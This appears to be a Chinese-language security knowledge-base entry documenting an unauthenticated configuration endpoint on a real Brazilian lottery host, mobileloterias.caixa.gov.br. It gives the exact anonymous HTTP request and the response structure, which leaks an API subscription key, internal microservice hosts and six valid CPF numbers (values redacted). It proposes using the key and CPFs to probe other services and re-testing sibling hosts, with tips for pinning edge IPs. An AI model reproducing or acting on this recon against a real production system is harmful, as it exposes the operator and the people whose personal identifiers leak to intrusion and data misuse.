# CAIXA SILCE 兑奖核验主机：配置端点完全匿名（连 Subcanal 都不需要）

同族条目：`caixa-silce-rest-base64-subcanal-unauth-config-leak`（kb id=1723，www.loteriasonline，缺 Subcanal → 403）。
本条差异：**换主机 + 门禁更弱**——mobileloterias 上同一端点省略 Subcanal 仍然 200。

## 调用契约
- 后端前缀：`/silce-servico-rest/rest/v1/`
- 资源以 `base64(path)` 作 URL 段，尾部必须带 `/`
- 本主机：**不需要** `Subcanal` 头（对照主机需要 `Subcanal: 1`）

## 基线
```
GET / HTTP/2
Host: mobileloterias.caixa.gov.br

HTTP/2 302
location: /silce-web/
```

## 核心请求（全部匿名）
```
GET /silce-servico-rest/rest/v1/cGFyYW1ldHJvcy9jb25maWd1cmF2ZWlzLXdlYg==/ HTTP/2
Host: mobileloterias.caixa.gov.br
Accept: application/json, text/plain, */*
（无 Authorization / 无 Cookie / 无 Subcanal）

HTTP/2 200
content-type: application/json
content-length: 2445
```

body（节选，密钥与 CPF 已脱敏）：
```json
{
  "versao": "2.99.10.41",
  "dataHoraServidor": "<ts>",
  "payload": {
    "mapa": {
      "habilitaVendaCotasBolao": true,
      "nuvemApikey": "<REDACTED>",
      "hostMicroServicoBff": "https://<internal-host>/loterias-web/bff/v1",
      "hostMicroServicoCarrinhoProducao": "https://<internal-host>/loterias-web/carrinho/v1",
      "hostMicroServicoBffPiloto": "https://<internal-pilot-host>/loterias-web-plt/bff/v1",
      "hostMicroServicoConferenciaAposta": "https://mobileloterias.<org>/silce-servico-rest/rest/v2",
      "hostMicroServicoApostadorHabilitado": "<CPF1>;<CPF2>;<CPF3>;<CPF4>;<CPF5>;<CPF6>",
      "linkDownload": "..."
    }
  }
}
```

## 判据
| 请求 | 回显 | 含义 |
|---|---|---|
| 配置端点，零头 | `200` / 2445B JSON，含 nuvemApikey | 匿名配置泄露成立 |
| 配置端点，换边缘 IP | `200` / 2445B | 非单节点缓存 |
| 同主机业务路由 `b64("carrinhos")` + `Subcanal: 1` | `401` 67B `{"codigo":"252AF53-104AF53-NAE","mensagem":"Unauthorized","tipo":2}` | 业务面仍受 Bearer 门禁 |
| 同端点打 www.loteriasonline 且不带 Subcanal | `403` 114B `{"mensagem":"Requisição inválida."}` | 对照：门禁差异真实存在 |
| 随机 b64 路径 | `404` 55B `{"codigo":"30LI67-NFE","mensagem":"Not Found","tipo":2}` | 路由不存在（阴性对照） |

## 泄露内容与用途
- `nuvemApikey`：APIM 订阅密钥，可用于同组织其它 APIM 面的订阅密钥尝试；
- `hostMicroServico*`：生产与试点两套内部微服务基址（bff / apostador / carrinho、`loterias-web-plt/*`、本机 `rest/v2`、www.loteriasonline v2、试点新兑奖前端）；
- 6 个 **mod-11 校验有效**的真实 CPF 白名单：可作跨面按 CPF 探测的种子（授权范围内使用）；
- 每个响应回吐 `versao` 与精确服务器时间，可用于版本比对与时间源确认。

## 边界
- 客户业务数据端点（carrinhos / apostas / compras / historico-apostas）统一 401 Bearer；
- 本主机此前只被当作 v2 核验主机登记，v1 配置面从未测过——横向同族主机值得逐一重测该端点。

## 失败排查
| 现象 | 原因 |
|---|---|
| 403 114B「Requisição inválida」 | 打到 www.loteriasonline，该主机强制 `Subcanal: 1` |
| 404 55B `30LI67-NFE` | 路径段未 base64 或缺尾部 `/` |
| 200 但 HTML | 命中 `/silce-web/` SPA fallback |
| 假 200 / 证书异常 | 缺 `--noproxy '*'`（系统代理/fake-ip 中间盒） |
| TLS 落到错误后端 | 需 `--resolve <host>:443:<azion-edge-ip>` 钉边缘 |